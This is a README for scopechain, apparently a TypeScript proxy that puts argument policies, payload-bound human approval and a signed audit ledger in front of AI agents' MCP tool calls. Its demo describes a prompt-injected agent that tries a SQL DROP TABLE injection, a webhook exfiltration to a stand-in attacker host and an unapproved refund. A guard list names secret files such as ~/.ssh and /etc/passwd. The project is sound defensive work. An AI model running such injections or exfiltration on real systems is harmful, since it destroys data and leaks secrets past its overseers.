# scopechain (v1.0)

A minimal, production-clean, drop-in **Model Context Protocol (MCP)** runtime policy and payload-bound Human-in-the-Loop (HITL) enforcement proxy written in strict TypeScript (Node.js 20+, ESM).

Wrap an existing MCP server (`stdio` or Streamable HTTP `2026-07-28`) in under 5 minutes and stop destructive tool calls deterministically—with atomic single-use (`max_calls=1`) payload-bound approvals and a tamper-evident Ed25519 receipt ledger.

## Features

- **Dual MCP Interception Modes (`src/proxy/`)**
  - `stdio` wrapper (`scopechain wrap`) built on `@modelcontextprotocol/server` & `@modelcontextprotocol/client` v2.
  - Streamable HTTP (`2026-07-28`) reverse proxy (`scopechain serve`) enforcing `Mcp-Method` and `Mcp-Name` header agreement with the JSON-RPC body while passing standard OAuth 2.1 / MCP auth headers (`Authorization`, `Mcp-Session-Id`) through intact.
  - Correlates W3C `traceparent` from `params._meta` (auto-generating one if absent) and completely ignores untrusted tool annotations like `readOnlyHint`.
- **Deterministic Argument Policy Engine (`src/policy/`)**
  - Fail-closed `policy.yaml` validated with Zod v4 (`ALLOW`, `DENY`, `REQUIRE_APPROVAL`).
  - Built-in evaluators:
    - `sql_readonly`: AST-based SQL enforcement (`node-sql-parser`) blocking `DROP`, `DELETE`, `UPDATE`, `INSERT`, `ALTER`, `TRUNCATE`, nested mutations, locking clauses, and multi-statement queries regardless of comments or casing.
    - `numeric_cap`: Threshold checks (e.g., `amount > 500` -> `REQUIRE_APPROVAL`, `amount > 50000` -> `DENY`).
    - `path_and_egress_guard`: Blocks sensitive filesystem patterns (`~/.ssh`, `.env`, `/etc/passwd`, traversal `..`) and enforces an explicit HTTPS domain allowlist + private/metadata IP blocking.
- **Payload-Bound HITL Approval Broker (`src/hitl/`)**
  - Canonicalizes `{ toolName, arguments }` using RFC 8785 JCS and hashes with SHA-256 (`payload_hash`).
  - Persists pending approvals in SQLite (`better-sqlite3`) and notifies via terminal `stderr` prompts or optional Slack Incoming Webhooks.
  - Localhost decision endpoint (`POST /approvals/:id/decision`) + CLI (`scopechain approve <id>` / `scopechain deny <id>`).
  - Atomic `BEGIN IMMEDIATE` SQLite consumption verifies `status === 'APPROVED'`, `expires_at > now`, byte-for-byte `payload_hash` match, and flips `consumed = 0 -> 1` (`max_calls=1` replay protection).
- **Tamper-Evident Ed25519 Receipt Ledger (`src/ledger/`)**
  - Auto-generates an Ed25519 keypair in `~/.scopechain/keys` (`0600` private key).
  - Serializes chained receipts (`prev_hash -> curr_hash`, Ed25519 signed) inside SQLite for every `ALLOW`, `DENY`, and `HITL` outcome.
  - `scopechain verify-ledger` walks the chain and exits non-zero if any row was modified or deleted.

## 5-Minute Quickstart

```bash
npm install
npm run build
```

### Run the 30-Second Attack Demo

```bash
npm run demo
```

The demo simulates a prompt-injected agent attempting:
1. `run_sql("SELECT * FROM users; DROP TABLE users;--")` -> **DENIED** by AST parser.
2. `send_webhook("https://evil.attacker.example/exfil", ...)` -> **DENIED** by egress allowlist.
3. `issue_refund({ account: "acct_8492", amount: 4500 })` -> **PAUSED** for payload-bound HITL; demonstrates argument mutation failing hash check, valid approval executing once, and replay failing atomically.
4. `scopechain verify-ledger` -> cryptographically verifies every receipt link and Ed25519 signature.

### Wrap an Existing `stdio` MCP Server

```bash
node dist/src/cli.js wrap --policy ./policy.yaml -- npx -y @modelcontextprotocol/server-postgres
```

### Reverse-Proxy a Streamable HTTP MCP Server

```bash
node dist/src/cli.js serve \
  --policy ./policy.yaml \
  --target http://localhost:3001/mcp \
  --port 4000
```

### Approve / Deny a Pending HITL Request

```bash
node dist/src/cli.js approve apr_0123456789abcdef01234567
node dist/src/cli.js deny    apr_0123456789abcdef01234567
```

### Verify Receipt Ledger Integrity

```bash
node dist/src/cli.js verify-ledger --policy ./policy.yaml
```

## Running Tests

```bash
npm test
npm run lint
npm run build
```

## License

Apache-2.0. See [LICENSE](./LICENSE).
